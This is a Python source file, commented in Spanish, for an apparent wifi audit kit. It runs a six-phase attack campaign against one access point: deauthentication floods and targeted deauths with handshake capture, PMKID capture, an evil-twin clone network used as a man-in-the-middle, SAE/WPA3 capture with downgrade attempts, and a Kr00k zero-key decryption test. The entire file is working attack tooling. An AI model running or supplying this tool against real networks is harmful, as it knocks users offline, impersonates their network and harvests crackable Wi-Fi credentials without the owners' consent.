#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""kit · wifi-super / super-multiattack (v1.50.0): campaña de 6 fases sobre
UN AP, derivada de wifi-multi. Se eligen las fases con --ataques separado por
comas y cada fase pregunta/actúa como su modo suelto:

  1) deauth broadcast + captura      (wifi-multi tal cual)
  2) deauth DIRIGIDO al cliente +    (los clientes con PMF ignoran el
     captura                          broadcast; el dirigido no tanto)
  3) PMKID con hcxdumptool           (funciona con APs PMF-capables incluso
                                      sin clientes; sus tramas protegidas
                                      son el equivalente «con PMF»)
  4) MITM: clon de la red en una TERCERA interfaz (hostapd, WPA2 con clave
     inventada y SIN PMF) mientras el inyector sigue lanzando deauths
     (broadcast y dirigido = «sin PMF») contra el AP real; los clientes que
     caen del AP real pueden caer en el clon y su 4-way handshake se captura
     en la propia interfaz del clon (M1+M2 convertibles offline aunque no
     conozcamos la PSK).
  5) SAE/WPA3 dirigido (wifi-wpa3 con hcxdumptool -o): el propio
     hcxdumptool negocia SAE con el AP, así que captura M1/M2 (→ 22000)
     aunque el cliente real tenga PMF y ignore todos los deauths. De paso
     prueba el downgrade WPA3→WPA2 de forma oportunista: si un cliente cae
     a WPA2, su EAPOL clásico sale en la misma captura.
  6) Kr00k (CVE-2019-15122): deauth + captura de las tramas del cliente y
     prueba de descifrado CCMP con clave ALL-CERO validando el MIC. Veredicto
     por dispositivo (fuga de keystream), sin hash offline.

Cobertura PMF honesta: aireplay-ng solo sabe enviar deauths SIN cifrar
(los clientes con PMF los descartan). La vía «con PMF» la dan la fase 3
(hcxdumptool), la fase 4 (el clon nunca negocia MFP: ieee80211w=0) y la
fase 5 (SAE propio del hcxdumptool)."""
import argparse
import os
import shutil
import signal
import subprocess
import sys
import time
from pathlib import Path
from types import SimpleNamespace

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from i18n import t  # noqa: E402
import extras_multi  # noqa: E402

SCRIPT_DIR = Path(__file__).resolve().parent
NOMBRES = {
    1: "deauth broadcast + captura",
    2: "deauth dirigido al cliente + captura",
    3: "PMKID (hcxdumptool)",
    4: "MITM: clon de red + deauth",
    5: "SAE/WPA3 dirigido (hcxdumptool -o)",
    6: "Kr00k (clave CCMP cero)",
}
_interrumpido = False


def parse_ataques(texto):
    """'1,2,3,4' → [1,2,3,4] sin duplicados, en el orden dado."""
    fases = []
    for trozo in (texto or "").replace(" ", "").split(","):
        if not trozo:
            continue
        if trozo not in ("1", "2", "3", "4", "5", "6"):
            raise ValueError(t("super.invalid_fase",
                               "cada fase debe ser 1, 2, 3, 4, 5 o 6 "
                               "(separadas por comas)"))
        if int(trozo) not in fases:
            fases.append(int(trozo))
    if not fases:
        raise ValueError(t("super.no_fases",
                           "usa --ataques con fases separadas por comas, "
                           "p. ej. 1,2,3,4"))
    return fases


def _ns_multi(args, cliente):
    """Namespace compatible con extras_multi._multi_uno para una fase dada."""
    return SimpleNamespace(interfaz=args.interfaz, bssid=args.bssid,
                           canal=args.canal, cliente=cliente,
                           inyector=args.inyector, remoto=None,
                           remoto_ruta=None, remoto_interfaz=None,
                           golpes=args.golpes, rafaga=args.rafaga,
                           intervalo=args.intervalo, segundos=args.segundos)


def _ultimo_cliente(carpeta, bssid):
    """Primer cliente visto en el CSV más reciente de wifi-multi/wifi-super."""
    csvs = sorted(carpeta.glob("wifi-multi_*-*.csv")) + \
        sorted(carpeta.glob("wifi-super_*-*.csv"))
    for csv in reversed(csvs):
        clientes = sorted(extras_multi._clientes_del_csv(str(csv), bssid))
        if clientes:
            return clientes[0]
    return None


def _essid_del_csv(carpeta, bssid):
    """ESSID del BSSID en el CSV más reciente (para el SSID del clon)."""
    csvs = sorted(carpeta.glob("wifi-multi_*-*.csv")) + \
        sorted(carpeta.glob("wifi-super_*-*.csv"))
    for csv in reversed(csvs):
        try:
            lineas = csv.read_text(encoding="utf-8",
                                   errors="replace").splitlines()
        except OSError:
            continue
        for linea in lineas:
            if linea.upper().startswith(bssid.upper()):
                campos = [c.strip() for c in linea.split(",")]
                if len(campos) > 13 and campos[13]:
                    return campos[13]
    return ""


def _fase_pmkid(args, seco=False):
    orden = [sys.executable, str(SCRIPT_DIR / "extras_wifi.py"),
             "wifi-pmkid", "--interfaz", args.inyector, "--bssid",
             args.bssid, "--canal", str(args.canal),
             "--segundos", str(min(args.segundos, 600))]
    if seco:
        print("Plan: " + t("super.pmkid_plan",
                           "PMKID con hcxdumptool desde el plano inyector "
                           "(cambiará su MAC/modo durante la fase)",
                           ))
        print("  " + " ".join(orden))
        return 0
    try:
        return subprocess.run(orden, timeout=args.segundos + 240,
                              check=False).returncode
    except (OSError, subprocess.SubprocessError):
        print(t("super.pmkid_failed", "el PMKID no pudo ejecutarse"))
        return 3


def _fase_sae(args, seco=False):
    orden = [sys.executable, str(SCRIPT_DIR / "extras_wifi.py"),
             "wifi-wpa3", "--interfaz", args.inyector, "--bssid",
             args.bssid, "--canal", str(args.canal),
             "--segundos", str(min(args.segundos, 600))]
    if seco:
        print("Plan: " + t("super.sae_plan",
                           "captura SAE/WPA3 dirigida con hcxdumptool desde "
                           "el plano inyector (negocia su propio SAE con el "
                           "AP; el downgrade WPA2 se prueba de paso)"))
        print("  " + " ".join(orden))
        return 0
    try:
        return subprocess.run(orden, timeout=args.segundos + 240,
                              check=False).returncode
    except (OSError, subprocess.SubprocessError):
        print(t("super.sae_failed", "la captura SAE no pudo ejecutarse"))
        return 3


def _fase_kr00k(args, cliente=None, seco=False):
    orden = [sys.executable, str(SCRIPT_DIR / "extras_wifi.py"),
             "wifi-kr00k", "--interfaz", args.interfaz, "--bssid",
             args.bssid, "--canal", str(args.canal), "--inyector",
             args.inyector, "--segundos", str(min(args.segundos, 600))]
    if cliente:
        orden += ["--cliente", cliente]
    if seco:
        print("Plan: " + t("super.kr00k_plan",
                           "deauth + captura de tramas del cliente y prueba "
                           "de descifrado CCMP con clave cero (Kr00k)"))
        print("  " + " ".join(orden))
        return 0
    try:
        _reasegurar_monitor(args.interfaz)  # las fases 1-2 pueden no haberse
        return subprocess.run(orden, timeout=args.segundos + 240,
                              check=False).returncode
    except (OSError, subprocess.SubprocessError):
        print(t("super.kr00k_failed", "la prueba Kr00k no pudo ejecutarse"))
        return 3


def _reasegurar_monitor(interfaz):
    """Tras hcxdumptool la interfaz puede quedar fuera de monitor; y si las
    fases 1-2 no se han lanzado, puede que ni exista (crearla desde la base)."""
    if extras_multi._modo_monitor(interfaz) == "monitor":
        return
    iw = shutil.which("iw") or shutil.which("iw", path="/usr/sbin:/sbin")
    if not iw:
        return
    ausente = subprocess.run([iw, "dev", interfaz, "info"],
                             capture_output=True, timeout=10,
                             check=False).returncode != 0
    if ausente and interfaz.endswith("mon"):
        base = interfaz[:-3]
        nmcli = shutil.which("nmcli")
        if nmcli:  # que NetworkManager no se quede la interfaz al nacer
            subprocess.run([nmcli, "device", "set", interfaz, "managed",
                            "no"], capture_output=True, timeout=15,
                           check=False)
        subprocess.run([iw, "dev", base, "interface", "add", interfaz,
                        "type", "monitor"], capture_output=True,
                       timeout=15, check=False)
    subprocess.run([iw, "dev", interfaz, "set", "type", "monitor"],
                   capture_output=True, timeout=15, check=False)
    subprocess.run(["ip", "link", "set", interfaz, "up"],
                   capture_output=True, timeout=15, check=False)


def _fase_mitm(args, cliente, seco):
    if not args.twin_interfaz:
        raise ValueError(t("super.twin_required",
                           "la fase 4 pide --twin-interfaz (interfaz "
                           "managed que emitirá el clon; puede ser la base "
                           "de la de captura: el monitor se desactiva solo)"))
    if args.twin_interfaz == args.inyector:
        raise ValueError(t("super.twin_same",
                           "--twin-interfaz no puede ser el plano inyector"))
    if seco:
        print("Plan: " + t("super.twin_plan",
                           "clon WPA2 (sin PMF) en {twin} + deauths "
                           "broadcast y dirigido desde {inyector}; captura "
                           "del handshake en la interfaz del clon",
                           twin=args.twin_interfaz, inyector=args.inyector))
        return 0
    tcpdump = shutil.which("tcpdump") or shutil.which("tcpdump",
                                                      path="/usr/sbin")
    conversor = shutil.which("hcxpcapngtool")
    if not tcpdump:
        raise ValueError(t("super.missing_tcpdump", "falta tcpdump"))
    if not conversor:
        raise ValueError(t("super.missing_hcx", "falta hcxpcapngtool"))
    ssid = args.twin_ssid or _essid_del_csv(
        extras_multi._home_usuario() / "capturas_wifi", args.bssid)
    if not ssid:
        raise ValueError(t("super.twin_sin_ssid",
                           "no he podido deducir el ESSID del AP; pasa "
                           "--twin-ssid explícitamente"))
    clave = args.twin_clave or "kitauditoria"
    carpeta = extras_multi._home_usuario() / "capturas_wifi"
    carpeta.mkdir(exist_ok=True)
    base = carpeta / f"wifi-super_{time.strftime('%Y%m%d-%H%M%S')}-twin"
    print(t("super.twin_start",
            "clon '{ssid}' en {twin} (canal {canal}, clave inventada, sin "
            "PMF) mientras {inyector} lanza deauths al AP real; captura en "
            "{pcap}", ssid=ssid, twin=args.twin_interfaz, canal=args.canal,
            inyector=args.inyector, pcap=str(base) + ".pcap"))
    gemela = subprocess.Popen(
        [sys.executable, str(SCRIPT_DIR / "extras_wifi.py"),
         "wifi-evil-twin", "--interfaz", args.twin_interfaz, "--ssid", ssid,
         "--canal", str(args.canal), "--segundos", str(min(args.segundos,
                                                           600)),
         "--clave", clave],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    cazador = None
    try:
        time.sleep(5)  # hostapd sube la interfaz; tcpdump se engancha luego
        cazador = subprocess.Popen(
            [tcpdump, "-i", args.twin_interfaz, "-w", str(base) + ".pcap"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            preexec_fn=extras_multi._limitar_captura)
        while gemela.poll() is None and not _interrumpido:
            destinos = [None] + ([cliente] if cliente else [])
            for dest in destinos:
                orden = [sys.executable, str(SCRIPT_DIR / "extras_wifi.py"),
                         "wifi-deauth", "--interfaz", args.inyector,
                         "--bssid", args.bssid, "--canal", str(args.canal),
                         "--golpes", str(args.rafaga)]
                if dest:
                    orden += ["--cliente", dest]
                try:
                    subprocess.run(orden, stdout=subprocess.DEVNULL,
                                   stderr=subprocess.DEVNULL,
                                   timeout=6 * args.rafaga + 60, check=False)
                except (OSError, subprocess.SubprocessError):
                    pass
            for _ in range(args.intervalo):
                if gemela.poll() is not None or _interrumpido:
                    break
                time.sleep(1)
    finally:
        if cazador:
            try:
                os.killpg(cazador.pid, signal.SIGTERM)
                for _ in range(10):
                    if cazador.poll() is not None:
                        break
                    time.sleep(0.5)
                if cazador.poll() is None:
                    os.killpg(cazador.pid, signal.SIGKILL)
            except (ProcessLookupError, PermissionError):
                pass
    destino = Path(str(base) + ".22000")
    pcap = Path(str(base) + ".pcap")
    try:
        subprocess.run([conversor, "-o", str(destino), str(pcap)],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                       timeout=120, check=False)
    except (OSError, subprocess.SubprocessError):
        pass
    try:
        if "WPA*02*" in destino.read_text(encoding="utf-8", errors="replace"):
            print(t("super.mitm_handshake",
                    "handshake capturado en el clon: {artefacto}",
                    artefacto=destino))
            return 0
    except OSError:
        pass
    print(t("super.mitm_sin_handshake",
            "sin handshake en el clon (captura parcial en {pcap})",
            pcap=pcap))
    return 3


def wifi_super(args, seco=False):
    global _interrumpido
    fases = parse_ataques(args.ataques)
    if not extras_multi.BSSID_RE.match(args.bssid or ""):
        raise ValueError(t("multi.invalid_bssid", "BSSID inválido"))
    if not 1 <= args.canal <= 233:
        raise ValueError(t("multi.invalid_channel", "canal fuera de 1..233"))
    if not args.inyector:
        raise ValueError(t("super.injector_required",
                           "wifi-super usa siempre --inyector (segunda "
                           "interfaz local en monitor)"))
    if args.interfaz == args.inyector:
        raise ValueError(t("multi.same_interface",
                           "captura e inyector deben ser interfaces "
                           "distintas (para eso es el multi-ataque)"))
    if not 10 <= args.segundos <= 1800:
        raise ValueError(t("multi.invalid_duration",
                           "--segundos entre 10 y 1800"))
    if not 1 <= args.rafaga <= 50 or not 0 <= args.golpes <= 200:
        raise ValueError(t("multi.invalid_bursts",
                           "--rafaga 1..50 y --golpes 0..200 (0 = repetir "
                           "cada intervalo hasta el final de la captura)"))
    if 4 in fases:
        if not args.twin_interfaz:
            raise ValueError(t("super.twin_required",
                               "la fase 4 pide --twin-interfaz (interfaz "
                               "managed que emitirá el clon; puede ser la "
                               "base de la de captura: el monitor se "
                               "desactiva solo)"))
        if args.twin_interfaz == args.inyector:
            raise ValueError(t("super.twin_same",
                               "--twin-interfaz no puede ser el plano "
                               "inyector"))
    if seco:
        for fase in fases:
            print(t("super.fase_plan", "fase {f}: {nombre}", f=fase,
                    nombre=NOMBRES[fase]))
            if fase in (1, 2):
                extras_multi._multi_uno(_ns_multi(args, args.cliente
                                                  if fase == 2 else None),
                                        True)
            elif fase == 3:
                _fase_pmkid(args, True)
            elif fase == 5:
                _fase_sae(args, True)
            elif fase == 6:
                _fase_kr00k(args, args.cliente, True)
            else:
                _fase_mitm(args, args.cliente, True)
        return 0

    def _interrupcion(_sig, _frame):
        global _interrumpido
        _interrumpido = True
        extras_multi._interrumpido = True

    anterior_int = signal.signal(signal.SIGINT, _interrupcion)
    anterior_term = signal.signal(signal.SIGTERM, _interrupcion)
    carpeta = extras_multi._home_usuario() / "capturas_wifi"
    rcs = {}
    cliente = args.cliente
    try:
        for fase in fases:
            if _interrumpido:
                break
            print(t("super.fase_inicio", "══ fase {f}/6: {nombre} ══",
                    f=fase, nombre=NOMBRES[fase]))
            if fase == 1:
                rcs[1] = extras_multi._multi_uno(_ns_multi(args, None))
            elif fase == 2:
                if not cliente:
                    cliente = _ultimo_cliente(carpeta, args.bssid)
                    if cliente:
                        print(t("super.cliente_autodetectado",
                                "cliente autodetectado para el deauth "
                                "dirigido: {mac}", mac=cliente))
                if not cliente:
                    print(t("super.sin_cliente",
                            "fase 2 omitida: sin cliente objetivo (asocia "
                            "un dispositivo o pasa --cliente)"))
                    rcs[2] = 1
                else:
                    rcs[2] = extras_multi._multi_uno(_ns_multi(args, cliente))
            elif fase == 3:
                rcs[3] = _fase_pmkid(args)
            elif fase == 4:
                _reasegurar_monitor(args.inyector)
                rcs[4] = _fase_mitm(args, cliente, False)
            elif fase == 5:
                _reasegurar_monitor(args.inyector)
                rcs[5] = _fase_sae(args)
            elif fase == 6:
                rcs[6] = _fase_kr00k(args, cliente)
    finally:
        signal.signal(signal.SIGINT, anterior_int)
        signal.signal(signal.SIGTERM, anterior_term)
    print(t("super.summary", "resumen super-multiattack: {det}",
            det=", ".join(f"F{k}={v}" for k, v in sorted(rcs.items()))))
    if 0 in rcs.values():
        return 0
    return 130 if _interrumpido else 3


def main(argv=None):
    p = argparse.ArgumentParser(prog="extras_super.py")
    sub = p.add_subparsers(dest="modo", required=True)
    s = sub.add_parser("wifi-super")
    s.add_argument("--ataques", required=True,
                   help="fases separadas por comas: 1,2,3,4")
    s.add_argument("--interfaz", required=True,
                   help="interfaz de CAPTURA (monitor)")
    s.add_argument("--inyector", required=True,
                   help="segunda interfaz local (monitor)")
    s.add_argument("--bssid", required=True)
    s.add_argument("--canal", type=int, required=True)
    s.add_argument("--cliente", help="MAC para el deauth dirigido (fase 2)")
    s.add_argument("--segundos", type=int, default=600,
                   help="presupuesto POR fase (10-1800)")
    s.add_argument("--golpes", type=int, default=0)
    s.add_argument("--rafaga", type=int, default=3)
    s.add_argument("--intervalo", type=int, default=20)
    s.add_argument("--twin-interfaz",
                   help="fase 4: interfaz managed que emitirá el clon")
    s.add_argument("--twin-ssid", help="fase 4: SSID del clon "
                                       "(vacío = deducir del CSV)")
    s.add_argument("--twin-clave", help="fase 4: clave WPA2 del clon "
                                        "(8-63, vacía = inventada)")
    s.add_argument("--dry-run", action="store_true")
    args = p.parse_args(argv)
    try:
        return wifi_super(args, seco=args.dry_run)
    except ValueError as error:
        print(f"ERROR: {error}", file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
